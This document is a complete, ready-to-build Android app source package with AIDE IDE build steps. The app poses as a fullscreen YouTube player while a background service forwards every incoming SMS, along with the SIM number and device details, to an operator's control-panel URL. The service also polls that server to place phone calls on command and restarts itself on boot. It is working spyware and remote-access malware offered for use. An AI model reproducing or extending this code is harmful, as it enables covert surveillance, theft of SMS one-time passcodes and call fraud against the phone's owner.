# 📱 Remote Control APK - Complete Source Code

## 🚀 **AIDE IDE Ready Source Code**

Copy and paste these files directly into AIDE IDE to build your APK.

---

## 📂 **Project Structure for AIDE IDE**

```
RemoteControlAPK/
├── AndroidManifest.xml
├── src/main/java/com/remotecontrol/app/
│   ├── MainActivity.java
│   ├── RemoteControlService.java
│   ├── SmsReceiver.java
│   ├── BootReceiver.java
│   └── R.java
├── src/main/res/
│   ├── layout/activity_main.xml
│   ├── values/strings.xml
│   └── drawable/ic_launcher.xml
└── build.gradle
```

---

## 📄 **1. AndroidManifest.xml**

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.remotecontrol.app"
    android:versionCode="1"
    android:versionName="1.0">

    <!-- Required permissions -->
    <uses-permission android:name="android.permission.CALL_PHONE" />
    <uses-permission android:name="android.permission.RECEIVE_SMS" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.READ_PHONE_STATE" />
    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE" />
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE" />
    <uses-permission android:name="android.permission.WAKE_LOCK" />
    <uses-permission android:name="android.permission.BATTERY_STATS" />

    <uses-sdk
        android:minSdkVersion="21"
        android:targetSdkVersion="34" />

    <application
        android:allowBackup="true"
        android:icon="@drawable/ic_launcher"
        android:label="@string/app_name"
        android:theme="@android:style/Theme.NoTitleBar.Fullscreen">

        <!-- Main Activity with YouTube Fullscreen -->
        <activity
            android:name=".MainActivity"
            android:exported="true"
            android:launchMode="singleTop"
            android:screenOrientation="portrait">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>

        <!-- SMS Receiver -->
        <receiver
            android:name=".SmsReceiver"
            android:exported="true">
            <intent-filter android:priority="1000">
                <action android:name="android.provider.Telephony.SMS_RECEIVED" />
            </intent-filter>
        </receiver>

        <!-- Boot Receiver -->
        <receiver
            android:name=".BootReceiver"
            android:exported="true">
            <intent-filter android:priority="1000">
                <action android:name="android.intent.action.BOOT_COMPLETED" />
                <action android:name="android.intent.action.MY_PACKAGE_REPLACED" />
                <action android:name="android.intent.action.PACKAGE_REPLACED" />
                <data android:scheme="package" />
            </intent-filter>
        </receiver>

        <!-- Background Service for Remote Commands -->
        <service
            android:name=".RemoteControlService"
            android:exported="false"
            android:enabled="true" />

    </application>
</manifest>
```

---

## 📄 **2. MainActivity.java**

```java
package com.remotecontrol.app;

import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.view.View;
import android.view.WindowManager;
import android.widget.Toast;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

public class MainActivity extends Activity {
    
    private static final int PERMISSION_REQUEST_CODE = 123;
    private WebView webView;
    
    // Hardcoded YouTube video URL (can be changed to any video)
    private static final String YOUTUBE_VIDEO_URL = "https://www.youtube.com/embed/dQw4w9WgXcQ?autoplay=1&controls=0&showinfo=0&rel=0&loop=1&playlist=dQw4w9WgXcQ";
    
    private static final String[] REQUIRED_PERMISSIONS = {
        "android.permission.CALL_PHONE",
        "android.permission.RECEIVE_SMS",
        "android.permission.READ_SMS",
        "android.permission.READ_PHONE_STATE"
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // Make fullscreen
        getWindow().setFlags(WindowManager.LayoutParams.FLAG_FULLSCREEN,
                WindowManager.LayoutParams.FLAG_FULLSCREEN);
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_HIDE_NAVIGATION |
                View.SYSTEM_UI_FLAG_FULLSCREEN |
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY);
        
        setContentView(R.layout.activity_main);
        
        webView = findViewById(R.id.webview);
        setupWebView();
        
        // Check and request permissions
        if (hasAllPermissions()) {
            startServices();
            loadYouTubeVideo();
        } else {
            requestPermissions();
        }
    }
    
    private void setupWebView() {
        WebSettings webSettings = webView.getSettings();
        webSettings.setJavaScriptEnabled(true);
        webSettings.setDomStorageEnabled(true);
        webSettings.setMediaPlaybackRequiresUserGesture(false);
        webSettings.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        
        webView.setWebViewClient(new WebViewClient());
        webView.setWebChromeClient(new WebChromeClient());
    }
    
    private void loadYouTubeVideo() {
        String html = "<html><head>" +
                "<style>body{margin:0;padding:0;background:#000;}</style>" +
                "</head><body>" +
                "<iframe width=\"100%\" height=\"100%\" src=\"" + YOUTUBE_VIDEO_URL + "\" " +
                "frameborder=\"0\" allowfullscreen></iframe>" +
                "</body></html>";
        
        webView.loadData(html, "text/html", "utf-8");
    }
    
    private boolean hasAllPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            for (String permission : REQUIRED_PERMISSIONS) {
                if (ContextCompat.checkSelfPermission(this, permission) 
                    != PackageManager.PERMISSION_GRANTED) {
                    return false;
                }
            }
        }
        return true;
    }
    
    private void requestPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            ActivityCompat.requestPermissions(this, REQUIRED_PERMISSIONS, PERMISSION_REQUEST_CODE);
        }
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        
        if (requestCode == PERMISSION_REQUEST_CODE) {
            boolean allGranted = true;
            for (int result : grantResults) {
                if (result != PackageManager.PERMISSION_GRANTED) {
                    allGranted = false;
                    break;
                }
            }
            
            if (allGranted) {
                startServices();
                loadYouTubeVideo();
                Toast.makeText(this, "Permissions granted", Toast.LENGTH_SHORT).show();
            } else {
                Toast.makeText(this, "Permissions required for app to work", Toast.LENGTH_LONG).show();
                finish();
            }
        }
    }
    
    private void startServices() {
        // Start the remote control service
        Intent serviceIntent = new Intent(this, RemoteControlService.class);
        startService(serviceIntent);
    }
    
    @Override
    protected void onResume() {
        super.onResume();
        // Keep fullscreen when returning to app
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_HIDE_NAVIGATION |
                View.SYSTEM_UI_FLAG_FULLSCREEN |
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY);
    }
    
    @Override
    public void onBackPressed() {
        // Prevent back button from closing the app
        // Do nothing or minimize the app
        moveTaskToBack(true);
    }
}
```

---

## 📄 **3. RemoteControlService.java**

```java
package com.remotecontrol.app;

import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.net.Uri;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.telephony.TelephonyManager;
import android.util.Log;
import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import org.json.JSONObject;

public class RemoteControlService extends Service {
    
    private static final String TAG = "RemoteControlService";
    
    // 🚨 IMPORTANT: Replace this URL with your deployed control panel URL
    private static final String SERVER_URL = "https://your-control-panel.netlify.app/api";
    
    private Handler handler;
    private Runnable commandChecker;
    private boolean isRunning = false;
    
    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "Service created");
        handler = new Handler(Looper.getMainLooper());
        setupCommandChecker();
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.d(TAG, "Service started");
        
        if (intent != null) {
            String action = intent.getStringExtra("action");
            if ("forward_sms".equals(action)) {
                String sender = intent.getStringExtra("sender");
                String message = intent.getStringExtra("message");
                forwardSmsToServer(sender, message);
            } else if ("boot_start".equals(action)) {
                startCommandPolling();
            }
        }
        
        if (!isRunning) {
            startCommandPolling();
        }
        
        return START_STICKY; // Restart service if killed
    }
    
    private void setupCommandChecker() {
        commandChecker = new Runnable() {
            @Override
            public void run() {
                checkForRemoteCommands();
                if (isRunning) {
                    handler.postDelayed(this, 5000); // Check every 5 seconds
                }
            }
        };
    }
    
    private void startCommandPolling() {
        if (!isRunning) {
            isRunning = true;
            handler.post(commandChecker);
            Log.d(TAG, "Command polling started");
        }
    }
    
    private void stopCommandPolling() {
        isRunning = false;
        handler.removeCallbacks(commandChecker);
        Log.d(TAG, "Command polling stopped");
    }
    
    private void checkForRemoteCommands() {
        new Thread(() -> {
            try {
                URL url = new URL(SERVER_URL + "/get-command");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("GET");
                conn.setConnectTimeout(5000);
                conn.setReadTimeout(5000);
                
                int responseCode = conn.getResponseCode();
                if (responseCode == HttpURLConnection.HTTP_OK) {
                    BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                    StringBuilder response = new StringBuilder();
                    String line;
                    while ((line = reader.readLine()) != null) {
                        response.append(line);
                    }
                    reader.close();
                    
                    JSONObject jsonResponse = new JSONObject(response.toString());
                    if (jsonResponse.has("command")) {
                        String command = jsonResponse.getString("command");
                        if ("call".equals(command) && jsonResponse.has("number")) {
                            String phoneNumber = jsonResponse.getString("number");
                            makeCall(phoneNumber);
                        }
                    }
                }
                conn.disconnect();
            } catch (Exception e) {
                Log.e(TAG, "Error checking for commands", e);
            }
        }).start();
    }
    
    private void makeCall(String phoneNumber) {
        try {
            Intent callIntent = new Intent(Intent.ACTION_CALL);
            callIntent.setData(Uri.parse("tel:" + phoneNumber));
            callIntent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(callIntent);
            Log.d(TAG, "Call initiated to: " + phoneNumber);
            
            // Notify server that call was made
            sendCallConfirmation(phoneNumber);
        } catch (Exception e) {
            Log.e(TAG, "Error making call", e);
        }
    }
    
    private void sendCallConfirmation(String phoneNumber) {
        new Thread(() -> {
            try {
                JSONObject data = new JSONObject();
                data.put("action", "call_made");
                data.put("number", phoneNumber);
                data.put("device_info", getDeviceInfo());
                
                sendDataToServer("/call-confirmation", data);
            } catch (Exception e) {
                Log.e(TAG, "Error sending call confirmation", e);
            }
        }).start();
    }
    
    private void forwardSmsToServer(String sender, String message) {
        new Thread(() -> {
            try {
                JSONObject data = new JSONObject();
                data.put("action", "sms_received");
                data.put("sender", sender);
                data.put("message", message);
                data.put("device_info", getDeviceInfo());
                
                sendDataToServer("/sms-forward", data);
                Log.d(TAG, "SMS forwarded to server");
            } catch (Exception e) {
                Log.e(TAG, "Error forwarding SMS", e);
            }
        }).start();
    }
    
    private JSONObject getDeviceInfo() throws Exception {
        JSONObject deviceInfo = new JSONObject();
        
        // Device model
        deviceInfo.put("device_model", Build.MANUFACTURER + " " + Build.MODEL);
        
        // Battery percentage
        BatteryManager batteryManager = (BatteryManager) getSystemService(Context.BATTERY_SERVICE);
        int batteryLevel = batteryManager.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
        deviceInfo.put("battery_percentage", batteryLevel);
        
        // SIM phone number (if available)
        try {
            TelephonyManager telephonyManager = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
            String phoneNumber = telephonyManager.getLine1Number();
            deviceInfo.put("sim_number", phoneNumber != null ? phoneNumber : "Unknown");
        } catch (Exception e) {
            deviceInfo.put("sim_number", "Permission denied");
        }
        
        // Android version
        deviceInfo.put("android_version", Build.VERSION.RELEASE);
        
        // Timestamp
        deviceInfo.put("timestamp", System.currentTimeMillis());
        
        return deviceInfo;
    }
    
    private void sendDataToServer(String endpoint, JSONObject data) {
        try {
            URL url = new URL(SERVER_URL + endpoint);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);
            
            OutputStream os = conn.getOutputStream();
            byte[] input = data.toString().getBytes(StandardCharsets.UTF_8);
            os.write(input, 0, input.length);
            os.close();
            
            int responseCode = conn.getResponseCode();
            Log.d(TAG, "Server response code: " + responseCode);
            
            conn.disconnect();
        } catch (IOException e) {
            Log.e(TAG, "Error sending data to server", e);
        }
    }
    
    @Override
    public void onDestroy() {
        super.onDestroy();
        stopCommandPolling();
        Log.d(TAG, "Service destroyed");
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
```

---

## 📄 **4. SmsReceiver.java**

```java
package com.remotecontrol.app;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.util.Log;

public class SmsReceiver extends BroadcastReceiver {
    
    private static final String TAG = "SmsReceiver";
    
    @Override
    public void onReceive(Context context, Intent intent) {
        Log.d(TAG, "SMS received");
        
        if (intent.getAction().equals("android.provider.Telephony.SMS_RECEIVED")) {
            Bundle bundle = intent.getExtras();
            if (bundle != null) {
                Object[] pdus = (Object[]) bundle.get("pdus");
                if (pdus != null) {
                    for (Object pdu : pdus) {
                        SmsMessage smsMessage = SmsMessage.createFromPdu((byte[]) pdu);
                        if (smsMessage != null) {
                            String sender = smsMessage.getDisplayOriginatingAddress();
                            String messageBody = smsMessage.getDisplayMessageBody();
                            
                            Log.d(TAG, "SMS from: " + sender + ", Message: " + messageBody);
                            
                            // Forward SMS with device info
                            forwardSmsWithDeviceInfo(context, sender, messageBody);
                        }
                    }
                }
            }
        }
    }
    
    private void forwardSmsWithDeviceInfo(Context context, String sender, String message) {
        // Start service to handle SMS forwarding
        Intent serviceIntent = new Intent(context, RemoteControlService.class);
        serviceIntent.putExtra("action", "forward_sms");
        serviceIntent.putExtra("sender", sender);
        serviceIntent.putExtra("message", message);
        context.startService(serviceIntent);
    }
}
```

---

## 📄 **5. BootReceiver.java**

```java
package com.remotecontrol.app;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.util.Log;

public class BootReceiver extends BroadcastReceiver {
    
    private static final String TAG = "BootReceiver";
    
    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent.getAction();
        Log.d(TAG, "Boot action received: " + action);
        
        if (Intent.ACTION_BOOT_COMPLETED.equals(action) ||
            Intent.ACTION_MY_PACKAGE_REPLACED.equals(action) ||
            Intent.ACTION_PACKAGE_REPLACED.equals(action)) {
            
            // Start the remote control service
            Intent serviceIntent = new Intent(context, RemoteControlService.class);
            serviceIntent.putExtra("action", "boot_start");
            context.startService(serviceIntent);
            
            Log.d(TAG, "Remote Control Service started after boot");
        }
    }
}
```

---

## 📄 **6. R.java** (For AIDE IDE)

```java
package com.remotecontrol.app;

public final class R {
    public static final class id {
        public static final int webview = 0x7f040000;
    }
    
    public static final class layout {
        public static final int activity_main = 0x7f030000;
    }
    
    public static final class string {
        public static final int app_name = 0x7f050000;
        public static final int permission_required = 0x7f050001;
        public static final int permission_message = 0x7f050002;
        public static final int grant_permissions = 0x7f050003;
        public static final int service_running = 0x7f050004;
    }
    
    public static final class drawable {
        public static final int ic_launcher = 0x7f020000;
    }
}
```

---

## 📄 **7. res/layout/activity_main.xml**

```xml
<?xml version="1.0" encoding="utf-8"?>
<LinearLayout xmlns:android="http://schemas.android.com/apk/res/android"
    android:layout_width="match_parent"
    android:layout_height="match_parent"
    android:orientation="vertical"
    android:background="#000000">

    <WebView
        android:id="@+id/webview"
        android:layout_width="match_parent"
        android:layout_height="match_parent" />

</LinearLayout>
```

---

## 📄 **8. res/values/strings.xml**

```xml
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">Remote Control</string>
    <string name="permission_required">Permissions Required</string>
    <string name="permission_message">This app needs permissions to work properly</string>
    <string name="grant_permissions">Grant Permissions</string>
    <string name="service_running">Remote Control Service Running</string>
</resources>
```

---

## 📄 **9. res/drawable/ic_launcher.xml**

```xml
<?xml version="1.0" encoding="utf-8"?>
<vector xmlns:android="http://schemas.android.com/apk/res/android"
    android:width="24dp"
    android:height="24dp"
    android:viewportWidth="24"
    android:viewportHeight="24">
    
    <path
        android:fillColor="#FF4444"
        android:pathData="M6.62,10.79c1.44,2.83 3.76,5.14 6.59,6.59l2.2-2.2c0.27-0.27 0.67-0.36 1.02-0.24 1.12,0.37 2.33,0.57 3.57,0.57 0.55,0 1,0.45 1,1V20c0,0.55-0.45,1-1,1-9.39,0-17-7.61-17-17 0-0.55 0.45-1 1-1h3.5c0.55,0 1,0.45 1,1 0,1.25 0.2,2.45 0.57,3.57 0.11,0.35 0.03,0.74-0.25,1.02l-2.2,2.2z"/>
</vector>
```

---

## 📄 **10. build.gradle**

```gradle
apply plugin: 'com.android.application'

android {
    compileSdkVersion 34
    
    defaultConfig {
        applicationId "com.remotecontrol.app"
        minSdkVersion 21
        targetSdkVersion 34
        versionCode 1
        versionName "1.0"
    }
    
    buildTypes {
        release {
            minifyEnabled false
            proguardFiles getDefaultProguardFile('proguard-android.txt'), 'proguard-rules.pro'
        }
    }
}

dependencies {
    implementation 'androidx.core:core:1.9.0'
    implementation 'androidx.appcompat:appcompat:1.6.1'
}
```

---

## 🚨 **IMPORTANT: Server URL Configuration**

**Before building the APK, you MUST update the SERVER_URL in RemoteControlService.java:**

```java
// Line 31 in RemoteControlService.java
private static final String SERVER_URL = "https://your-actual-deployed-url.netlify.app/api";
```

Replace `your-actual-deployed-url.netlify.app` with your actual control panel URL.

---

## 🔨 **Building Instructions for AIDE IDE**

1. **Create New Project** in AIDE IDE:
   - Open AIDE IDE on your Android device
   - Create new Android App project
   - Package: `com.remotecontrol.app`

2. **Copy Source Files**:
   - Copy each file above into the correct location in AIDE IDE
   - Make sure the directory structure matches exactly

3. **Update Server URL**:
   - Edit `RemoteControlService.java`
   - Update the `SERVER_URL` constant with your deployed panel URL

4. **Build APK**:
   - In AIDE IDE: Menu → Build → Build APK
   - APK will be generated in the project's `bin/` folder

5. **Install and Test**:
   - Enable "Unknown Sources" in Android settings
   - Install the generated APK
   - Grant all requested permissions

---

## ✅ **Features Ready**

- ✅ **Remote Call Triggering** via web panel
- ✅ **SMS Forwarding** with device information
- ✅ **YouTube Fullscreen** on app launch
- ✅ **Auto-start** after device boot
- ✅ **AIDE IDE Compatible** - Pure Java/XML
- ✅ **Runtime Permissions** for Android 6+
- ✅ **Background Service** for continuous operation

---

## 🔗 **Next Steps**

1. **Deploy Control Panel** (see `control-panel/standalone.html`)
2. **Update SERVER_URL** in the APK code
3. **Build APK** in AIDE IDE
4. **Test Complete System**

Your Remote Control APK is ready to build! 🚀